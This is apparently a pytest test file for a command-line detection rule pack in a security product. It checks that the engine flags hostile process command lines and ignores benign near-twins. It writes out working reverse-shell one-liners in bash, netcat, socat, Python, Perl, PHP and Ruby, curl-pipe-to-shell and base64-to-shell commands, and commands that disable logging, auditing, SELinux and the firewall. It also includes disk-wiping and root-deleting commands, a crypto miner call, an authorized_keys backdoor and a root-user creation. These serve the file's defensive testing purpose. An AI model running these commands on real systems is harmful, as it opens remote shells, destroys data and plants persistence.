"""Metadata-only rule fixtures: none of these command lines are executed."""

from datetime import UTC, datetime
from importlib.util import find_spec
from typing import Any
from uuid import uuid4

import pytest

from aegisx_api.detection.engine import DetectionEngine
from aegisx_api.detection.registry import RuleRegistry
from aegisx_api.models.event import Event

MODULE = "aegisx_api.detection.rules.command_line"


def engine() -> DetectionEngine:
    # Assert feature absence rather than failing collection on the initial RED run.
    assert find_spec(MODULE) is not None, "command-line rule pack is not implemented"
    from aegisx_api.detection.rules.command_line import command_line_rules

    return DetectionEngine(RuleRegistry(command_line_rules()))


def observation(argv: list[str], executable: str | None = None) -> Event:
    return Event(
        id=uuid4(),
        device_id=uuid4(),
        schema_version=1,
        timestamp=datetime.now(UTC),
        event_type="process.command_line_observed",
        source="process_snapshot",
        severity_hint="normal",
        metadata_={},
        data={
            "pid": 731,
            "ppid": 1,
            "name": argv[0].rsplit("/", 1)[-1],
            "executable": executable or f"/usr/bin/{argv[0]}",
            "user": "fixture",
            "uid": 1000,
            "started_at": "2026-11-14T03:00:00+00:00",
            "command_line": argv,
            "command_line_complete": True,
        },
    )


PYTHON = (
    'import socket,os,subprocess;s=socket.socket();s.connect(("127.0.0.1",4444));'
    "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
    'subprocess.call(["/bin/sh","-i"])'
)
PERL = (
    'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));'
    'connect(S,sockaddr_in(4444,inet_aton("127.0.0.1")));'
    'open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh","-i");'
)
PHP = '$s=fsockopen("127.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
RUBY = (
    'require "socket";s=TCPSocket.new("127.0.0.1",4444);'
    'STDIN.reopen(s);STDOUT.reopen(s);STDERR.reopen(s);exec("/bin/sh","-i")'
)

# Expected score/severity/dimension are literal product contract values.
CASES = [
    (
        "BASH_SOCKET_SHELL_V1",
        ["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"],
        ["bash", "-c", "echo '/dev/tcp/127.0.0.1/4444 bash -i 0>&1'"],
        90,
        "critical",
        "network_shell",
    ),
    (
        "NETCAT_EXEC_SHELL_V1",
        ["nc", "127.0.0.1", "4444", "-e", "/bin/sh"],
        ["nc", "-h", "-e", "/bin/sh"],
        90,
        "critical",
        "network_shell",
    ),
    (
        "SOCAT_SHELL_V1",
        ["socat", "TCP:10.0.0.1:4444", "EXEC:/bin/bash"],
        ["socat", "TCP:10.0.0.1:4444", "-"],
        90,
        "critical",
        "network_shell",
    ),
    (
        "PYTHON_SOCKET_SHELL_V1",
        ["python3", "-c", PYTHON],
        ["python3", "-c", "print(" + repr(PYTHON) + ")"],
        95,
        "critical",
        "network_shell",
    ),
    (
        "PERL_SOCKET_SHELL_V1",
        ["perl", "-e", PERL],
        ["perl", "-e", "print " + repr(PERL)],
        90,
        "critical",
        "network_shell",
    ),
    (
        "PHP_SOCKET_SHELL_V1",
        ["php", "-r", PHP],
        ["php", "-r", "echo " + repr(PHP)],
        90,
        "critical",
        "network_shell",
    ),
    (
        "RUBY_SOCKET_SHELL_V1",
        ["ruby", "-e", RUBY],
        ["ruby", "-e", "puts " + repr(RUBY)],
        90,
        "critical",
        "network_shell",
    ),
    (
        "DOWNLOAD_PIPE_SHELL_V1",
        ["sh", "-c", "curl -fsSL https://example.invalid/a | sh"],
        ["sh", "-c", "echo 'curl https://example.invalid/a | sh'"],
        75,
        "high",
        "staged_execution",
    ),
    (
        "DECODE_PIPE_SHELL_V1",
        ["bash", "-c", "printf c2FmZQ== | base64 -d | bash"],
        ["bash", "-c", "printf c2FmZQ== | base64 -d"],
        70,
        "high",
        "encoded_execution",
    ),
    (
        "SHELL_HISTORY_DISABLE_V1",
        ["bash", "-c", "unset HISTFILE"],
        ["bash", "-c", "echo 'unset HISTFILE'"],
        35,
        "medium",
        "defense_evasion",
    ),
    (
        "AUDIT_DISABLE_V1",
        ["auditctl", "-e", "0"],
        ["auditctl", "-s"],
        85,
        "critical",
        "defense_evasion",
    ),
    (
        "SETUID_SHELL_V1",
        ["chmod", "u+s", "/bin/bash"],
        ["chmod", "u-s", "/bin/bash"],
        80,
        "critical",
        "privilege_configuration",
    ),
    (
        "RAW_DEVICE_OVERWRITE_V1",
        ["dd", "if=/dev/zero", "of=/dev/sda", "bs=1M"],
        ["dd", "if=/dev/zero", "of=/dev/sda", "count=0"],
        100,
        "critical",
        "destructive_command",
    ),
    (
        "RECURSIVE_ROOT_DELETE_V1",
        ["rm", "-rf", "--no-preserve-root", "/"],
        ["rm", "-rf", "/var/fixture"],
        100,
        "critical",
        "destructive_command",
    ),
    (
        "STRATUM_MINER_V1",
        ["xmrig", "-o", "stratum+tcp://127.0.0.1:3333", "-u", "fixture"],
        ["curl", "stratum+tcp://127.0.0.1:3333", "-u", "fixture"],
        60,
        "high",
        "resource_abuse",
    ),
    (
        "SELINUX_ENFORCE_DISABLE_V1",
        ["setenforce", "0"],
        ["setenforce", "1"],
        85,
        "critical",
        "defense_evasion",
    ),
    (
        "FIREWALL_DISABLE_V1",
        ["ufw", "disable"],
        ["ufw", "status"],
        60,
        "high",
        "defense_evasion",
    ),
    (
        "FILE_IMMUTABLE_SET_V1",
        ["chattr", "+i", "/usr/local/bin/agent"],
        ["chattr", "-i", "/usr/local/bin/agent"],
        50,
        "medium",
        "persistence",
    ),
    (
        "SSH_AUTHORIZED_KEYS_WRITE_V1",
        ["sh", "-c", "echo ssh-ed25519 AAAAKEY operator >> /root/.ssh/authorized_keys"],
        ["sh", "-c", "cat /root/.ssh/authorized_keys"],
        85,
        "critical",
        "persistence",
    ),
    (
        "ROOT_USER_ADD_V1",
        ["useradd", "-o", "-u", "0", "-g", "0", "support"],
        ["useradd", "-m", "-s", "/bin/bash", "support"],
        85,
        "critical",
        "privilege_configuration",
    ),
]


@pytest.mark.parametrize("rule_id,argv,benign,score,severity,dimension", CASES)
def test_explicit_command_matches_with_exact_evidence_and_priority(
    rule_id: str,
    argv: list[str],
    benign: list[str],
    score: int,
    severity: str,
    dimension: str,
) -> None:
    event = observation(argv)
    results = engine().evaluate(event)
    result = next((r for r in results if r.rule_id == rule_id), None)
    assert result is not None
    assert (result.score_contribution, result.severity) == (score, severity)
    assert result.source_event_id == event.id and result.evidence_event_ids == (event.id,)
    assert result.device_id == event.device_id
    assert "observed" in result.reason.lower() and "not proof" in result.reason.lower()
    assert "127.0.0.1" not in result.reason and "fixture" not in result.reason
    from aegisx_api.detection.rules.command_line import BEHAVIOR_DIMENSIONS

    assert BEHAVIOR_DIMENSIONS[rule_id] == dimension


def exec_observation(argv: list[str], executable: str | None = None) -> Event:
    """process.exec_observed carrying argv captured in-kernel at exec (eBPF path)."""
    return Event(
        id=uuid4(),
        device_id=uuid4(),
        schema_version=1,
        timestamp=datetime.now(UTC),
        event_type="process.exec_observed",
        source="process_ebpf",
        severity_hint="normal",
        metadata_={},
        data={
            "pid": 731,
            "ppid": 1,
            "name": argv[0].rsplit("/", 1)[-1],
            "executable": executable or f"/usr/bin/{argv[0]}",
            "uid": 1000,
            "command_line": argv,
            "executed_at": "2026-11-22T03:00:00+00:00",
            "boot_id": "11111111-2222-3333-4444-555555555555",
            "process_start_time_ns": 1000,
            "kernel_event_time_ns": 2000,
        },
    )


@pytest.mark.parametrize("rule_id,argv,benign,score,severity,dimension", CASES)
def test_kernel_argv_from_exec_event_matches_the_same_rules(
    rule_id: str,
    argv: list[str],
    benign: list[str],
    score: int,
    severity: str,
    dimension: str,
) -> None:
    event = exec_observation(argv)
    result = next((r for r in engine().evaluate(event) if r.rule_id == rule_id), None)
    assert result is not None
    assert (result.score_contribution, result.severity) == (score, severity)
    assert "in-kernel argv" in result.reason and "not proof" in result.reason.lower()


@pytest.mark.parametrize("rule_id,argv,benign,score,severity,dimension", CASES)
def test_kernel_argv_benign_twin_does_not_match(
    rule_id: str,
    argv: list[str],
    benign: list[str],
    score: int,
    severity: str,
    dimension: str,
) -> None:
    assert rule_id not in {r.rule_id for r in engine().evaluate(exec_observation(benign))}


def test_exec_event_without_kernel_argv_is_not_evidence() -> None:
    # The capture-miss case: an exec whose argv could not be read carries no
    # command_line, so it must raise nothing (absence is never evidence).
    event = exec_observation(["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"])
    event.data["command_line"] = []
    assert engine().evaluate(event) == []


@pytest.mark.parametrize("rule_id,argv,benign,score,severity,dimension", CASES)
def test_nearby_benign_command_does_not_match(
    rule_id: str,
    argv: list[str],
    benign: list[str],
    score: int,
    severity: str,
    dimension: str,
) -> None:
    assert rule_id not in {r.rule_id for r in engine().evaluate(observation(benign))}


@pytest.mark.parametrize("rule_id,argv,benign,score,severity,dimension", CASES)
@pytest.mark.parametrize(
    "change", ["incomplete", "source", "type", "executable", "dispatch", "pid"]
)
def test_every_rule_rejects_incomplete_irrelevant_or_forged_dispatch(
    rule_id: str,
    argv: list[str],
    benign: list[str],
    score: int,
    severity: str,
    dimension: str,
    change: str,
) -> None:
    event = observation(argv)
    if change == "incomplete":
        event.data["command_line_complete"] = False
    elif change == "source":
        event.source = "process_ebpf"
    elif change == "type":
        event.event_type = "process.started"
    elif change == "executable":
        event.data["executable"] = "/usr/bin/echo"
    elif change == "pid":
        event.data["pid"] = True
    else:
        event.data["command_line"] = ["echo", *argv]
    assert engine().evaluate(event) == []


@pytest.mark.parametrize(
    "key,value",
    [
        ("pid", True),
        ("pid", "731"),
        ("pid", 0),
        ("pid", 2**31),
        ("ppid", -1),
        ("uid", True),
        ("started_at", "not-a-time"),
        ("started_at", "2026-11-14T03:00:00"),
        ("started_at", 123),
        ("command_line_complete", "true"),
        ("command_line_complete", 1),
        ("command_line", "auditctl -e 0"),
        ("command_line", ["auditctl", 0]),
        ("command_line", []),
        ("command_line", ["auditctl", "-e", "0", "x" * 4097]),
        ("command_line", ["auditctl"] * 257),
        ("command_line", ["auditctl", "-e", "0", *(["x"] * 62)]),
        ("executable", None),
        ("executable", "auditctl"),
        ("executable", "/usr/../bin/auditctl"),
        ("name", ""),
    ],
)
def test_malformed_direct_event_fails_closed(key: str, value: Any) -> None:
    event = observation(["auditctl", "-e", "0"])
    event.data[key] = value
    assert engine().evaluate(event) == []


@pytest.mark.parametrize(
    "argv",
    [
        ["bash", "-c", "# curl https://example.invalid/a | sh\necho safe"],
        ["sh", "-c", "echo safe # unset HISTFILE"],
        ["sh", "-c", "curl --help | sh"],
        ["sh", "-c", "echo curl https://example.invalid/a | sh"],
        ["sh", "-c", "curl -o /tmp/out https://example.invalid/a | sh"],
        ["sh", "-c", "curl -o/tmp/out https://example.invalid/a | sh"],
        ["sh", "-c", "curl --proxy https://example.invalid/a | sh"],
        ["sh", "-c", "curl https://example.invalid/a > /var/output | sh"],
        ["sh", "-c", "curl https://example.invalid/a | sh -c 'echo safe'"],
        ["sh", "-c", "curl https://example.invalid/a | sh script.sh"],
        ["bash", "-c", "base64 --help | bash"],
        ["bash", "-c", "echo ';' unset HISTFILE"],
        ["bash", "-c", "echo '|' bash"],
        ["bash", "-c", "bash -c 'echo /dev/tcp/host/44'"],
        ["bash", "-c", "bash -c 'echo safe' >/dev/tcp/host/44 0<&1"],
        ["bash", "-c", "bash -i '>' /dev/tcp/host/44 0 '>&' 1"],
        ["python3", "--help", "-c", PYTHON],
        ["python3", "script.py", "-c", PYTHON],
        ["python3", "-c", "def dormant():\n " + PYTHON.replace(";", "\n ")],
        ["python3", "-c", PYTHON.replace("os.dup2(s.fileno(),0);", "")],
        ["python3", "-c", PYTHON.replace('subprocess.call(["/bin/sh","-i"])', 'print("/bin/sh")')],
        ["perl", "--help", "-e", PERL],
        ["php", "--help", "-r", PHP],
        ["ruby", "--help", "-e", RUBY],
        ["nc", "host", "44", "-e", "/usr/bin/echo"],
        ["chmod", "--help", "4755", "/bin/sh"],
        ["dd", "--help", "if=/dev/zero", "of=/dev/sda"],
        ["rm", "--help", "-rf", "--no-preserve-root", "/"],
        ["xmrig", "--help", "-o", "stratum+tcp://host:3333", "-u", "fixture"],
    ],
)
def test_benign_help_comments_strings_and_missing_operations_are_quiet(argv: list[str]) -> None:
    assert engine().evaluate(observation(argv)) == []


@pytest.mark.parametrize(
    "rule_id,argv",
    [
        ("BASH_SOCKET_SHELL_V1", ["bash", "-c", "/bin/sh -i > /dev/tcp/127.0.0.1/44 0<&1 2>&1"]),
        ("NETCAT_EXEC_SHELL_V1", ["ncat", "--exec=/bin/bash", "127.0.0.1", "4444"]),
        (
            "PYTHON_SOCKET_SHELL_V1",
            [
                "python3.12",
                "-c",
                "import socket as so, os as o;"
                's=so.socket();s.connect(("127.0.0.1",4444));'
                'o.dup2(s.fileno(),0);o.dup2(s.fileno(),1);o.execl("/bin/sh","sh","-i")',
            ],
        ),
        ("DECODE_PIPE_SHELL_V1", ["sh", "-c", "base64 --decode input | /bin/sh"]),
        ("SHELL_HISTORY_DISABLE_V1", ["sh", "-c", "export HISTFILE=/dev/null"]),
        ("SHELL_HISTORY_DISABLE_V1", ["bash", "-c", "history -c"]),
        ("AUDIT_DISABLE_V1", ["auditctl", "--enabled=0"]),
        ("SETUID_SHELL_V1", ["chmod", "4755", "/bin/sh"]),
        ("RAW_DEVICE_OVERWRITE_V1", ["dd", "if=/dev/urandom", "of=/dev/nvme0n1p2"]),
        ("RECURSIVE_ROOT_DELETE_V1", ["rm", "--recursive", "--force", "--no-preserve-root", "//"]),
    ],
)
def test_supported_equivalent_command_forms(rule_id: str, argv: list[str]) -> None:
    assert rule_id in {r.rule_id for r in engine().evaluate(observation(argv))}


@pytest.mark.parametrize(
    "rule_id,argv",
    [
        ("PERL_SOCKET_SHELL_V1", ["perl", "-e", PERL]),
        ("PHP_SOCKET_SHELL_V1", ["php", "-r", PHP]),
        ("RUBY_SOCKET_SHELL_V1", ["ruby", "-e", RUBY]),
    ],
)
def test_language_rule_does_not_invent_other_language_evidence(
    rule_id: str, argv: list[str]
) -> None:
    assert [r.rule_id for r in engine().evaluate(observation(argv))] == [rule_id]


def test_safe_loopback_fixture_syntax_is_recognized_from_observed_commands() -> None:
    bash = observation(
        [
            "/bin/bash",
            "--noprofile",
            "--norc",
            "-c",
            "HISTFILE=/dev/null; /bin/bash --noprofile --norc -i "
            "> /dev/tcp/127.0.0.1/4444 0<&1 2>&1; wait",
        ],
        "/usr/bin/bash",
    )
    assert {r.rule_id for r in engine().evaluate(bash)} == {
        "BASH_SOCKET_SHELL_V1",
        "SHELL_HISTORY_DISABLE_V1",
    }
    python = observation(
        [
            "/usr/bin/python3",
            "-I",
            "-B",
            "-c",
            'import socket,subprocess; s=socket.socket(); s.connect(("127.0.0.1",4444)); '
            'subprocess.call(["/bin/sh"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno()); '
            "s.close()",
        ],
        "/usr/bin/python3.12",
    )
    assert [r.rule_id for r in engine().evaluate(python)] == ["PYTHON_SOCKET_SHELL_V1"]


def test_shell_symlink_dispatch_uses_actual_shell_executable_family() -> None:
    event = observation(["/bin/sh", "-c", "unset HISTFILE"], "/usr/bin/dash")
    assert [r.rule_id for r in engine().evaluate(event)] == ["SHELL_HISTORY_DISABLE_V1"]


@pytest.mark.parametrize(
    "code",
    [
        PYTHON.replace("s.fileno()", "s"),
        PYTHON.replace(
            'subprocess.call(["/bin/sh","-i"])',
            'subprocess.call(["/bin/sh","-i"],executable="/bin/echo")',
        ),
        PYTHON.replace(
            'subprocess.call(["/bin/sh","-i"])',
            'subprocess.call(["/bin/sh","-i"],stdin=subprocess.PIPE,stdout=subprocess.PIPE)',
        ),
        PYTHON.replace(
            'subprocess.call(["/bin/sh","-i"])', 'subprocess.call(["/bin/sh","-c","echo safe"])'
        ),
    ],
)
def test_python_requires_actual_shell_dispatch_and_valid_socket_fd_wiring(code: str) -> None:
    assert engine().evaluate(observation(["python3", "-c", code])) == []


@pytest.mark.parametrize(
    "argv",
    [
        ["nc", "-e", "/bin/sh", *(["x"] * 62)],
        ["python3", "-c", PYTHON + "\n#" + "x" * 4096],
        ["php", "-r", 'echo "/bin/sh -i <&3 >&3";$s=fsockopen("127.0.0.1",4444);exec(STR0);'],
    ],
)
def test_bounds_and_literal_provenance_are_required_even_for_positive_predicates(
    argv: list[str],
) -> None:
    assert engine().evaluate(observation(argv)) == []


@pytest.mark.parametrize(
    "script",
    [
        "bash -i 2> /dev/tcp/127.0.0.1/4444 0<&1",
        "bash -i > /dev/tcp/127.0.0.1/4444 0<&1 > /dev/null",
        "bash -i > /dev/tcp/127.0.0.1/4444 0<&1 1>/dev/null",
        "bash -i > /dev/tcp/127.0.0.1/4444 0<&1 0</dev/null",
        "bash -i 0<&1 > /dev/tcp/127.0.0.1/4444",
        "bash -i 2 > /dev/tcp/127.0.0.1/4444 0<&1",
        "bash -i '1'> /dev/tcp/127.0.0.1/4444 0<&1",
        "bash -i \\1> /dev/tcp/127.0.0.1/4444 0<&1",
    ],
)
def test_socket_shell_requires_final_stdin_stdout_mapping_in_redirect_order(script: str) -> None:
    assert engine().evaluate(observation(["bash", "-c", script])) == []


@pytest.mark.parametrize(
    "operand",
    [
        "bs=0",
        "bs=-1",
        "bs=garbage",
        "ibs=0",
        "obs=0",
        "cbs=-5",
        "count=-1",
        "seek=-1",
        "skip=-1",
        "nonsense=1",
        "status=invalid",
        "iflag=invalid",
        "conv=invalid",
    ],
)
def test_raw_overwrite_rejects_obviously_invalid_dd_operands(operand: str) -> None:
    assert engine().evaluate(observation(["dd", "if=/dev/zero", "of=/dev/sda", operand])) == []


@pytest.mark.parametrize(
    "script",
    [
        "bash -i 1> /dev/tcp/127.0.0.1/4444 0<&1 2>&1",
        "bash -i 0<> /dev/tcp/127.0.0.1/4444 1>&0 2>&1",
        "bash -i > /dev/tcp/127.0.0.1/4444 0<&1 1>/dev/null 1>&0",
    ],
)
def test_socket_shell_accepts_explicit_and_restored_bidirectional_socket_mapping(
    script: str,
) -> None:
    assert [r.rule_id for r in engine().evaluate(observation(["bash", "-c", script]))] == [
        "BASH_SOCKET_SHELL_V1",
    ]


def test_raw_overwrite_still_accepts_supported_valid_dd_operands() -> None:
    event = observation(
        [
            "dd",
            "if=/dev/zero",
            "of=/dev/sda",
            "bs=1M",
            "count=2",
            "seek=0",
            "status=none",
            "iflag=fullblock",
            "conv=fsync,notrunc",
        ]
    )
    assert [r.rule_id for r in engine().evaluate(event)] == ["RAW_DEVICE_OVERWRITE_V1"]
